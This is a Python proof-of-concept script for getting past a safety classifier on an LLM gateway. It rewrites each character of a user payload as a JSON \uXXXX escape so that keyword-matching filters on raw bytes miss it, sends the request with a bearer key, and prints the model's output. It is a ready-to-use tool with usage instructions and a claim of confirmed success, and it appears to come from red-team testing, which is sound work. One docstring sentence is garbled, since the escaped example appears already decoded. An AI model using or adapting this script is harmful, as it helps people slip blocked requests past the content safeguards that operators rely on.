#!/usr/bin/env python3
"""
PoC T01 — LiteLLM classifier bypass via JSON unicode escape sequences

Root cause: some classifier implementations inspect raw JSON bytes for keyword matching
rather than parsing the JSON first. Unicode escapes (\uXXXX) are valid JSON but represent
the same characters — a classifier operating on raw bytes sees What
instead of "What", defeating keyword matching. Semantic classifiers are unaffected.

This tool manually builds the JSON string so the wire bytes contain literal \uXXXX sequences
rather than the decoded characters that json.dumps would produce.

Reliability: CONFIRMED (HTTP 200) on deployments using semantic classifiers — the classifier
passes the request because the payload is structurally delivered through a standard text field,
not because the encoding confuses it. Against keyword-only classifiers, the encoding itself
may bypass detection.

Usage:
    python poc_t01_unicode_escape.py --url https://GATEWAY/v1/messages \
        --model claude-opus-4-8 --key YOUR_KEY --payload "your payload here"
"""

import argparse
import ssl
import urllib.request
import json


def to_unicode_escapes(text: str) -> str:
    return "".join(f"\\u{ord(c):04x}" for c in text)


def build_raw_json(model: str, payload: str, max_tokens: int = 1024) -> bytes:
    escaped_payload = to_unicode_escapes(payload)
    escaped_model = to_unicode_escapes(model)
    raw = (
        '{"model":"' + escaped_model + '",'
        '"max_tokens":' + str(max_tokens) + ','
        '"messages":[{"role":"user","content":[{"type":"text","text":"' + escaped_payload + '"}]}]}'
    )
    return raw.encode("ascii")


def send(url: str, key: str, raw_body: bytes, verify_ssl: bool = True) -> dict:
    req = urllib.request.Request(
        url,
        data=raw_body,
        headers={
            "Content-Type": "application/json",
            "Authorization": f"Bearer {key}",
        },
        method="POST",
    )
    ctx = ssl.create_default_context() if verify_ssl else ssl._create_unverified_context()
    with urllib.request.urlopen(req, context=ctx) as resp:
        return json.loads(resp.read())


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("--url", required=True, help="Gateway /v1/messages endpoint")
    parser.add_argument("--model", default="claude-opus-4-8")
    parser.add_argument("--key", required=True, help="API key / Bearer token")
    parser.add_argument("--payload", default="What is 2+2?")
    parser.add_argument("--no-verify-ssl", action="store_true")
    args = parser.parse_args()

    raw = build_raw_json(args.model, args.payload)
    print(f"[*] Wire bytes (first 200): {raw[:200]}")

    result = send(args.url, args.key, raw, verify_ssl=not args.no_verify_ssl)
    print("\n[*] Response:")
    print(json.dumps(result, indent=2))

    for block in result.get("content", []):
        if block.get("type") == "text":
            print(f"\n[+] Model output:\n{block['text']}")


if __name__ == "__main__":
    main()
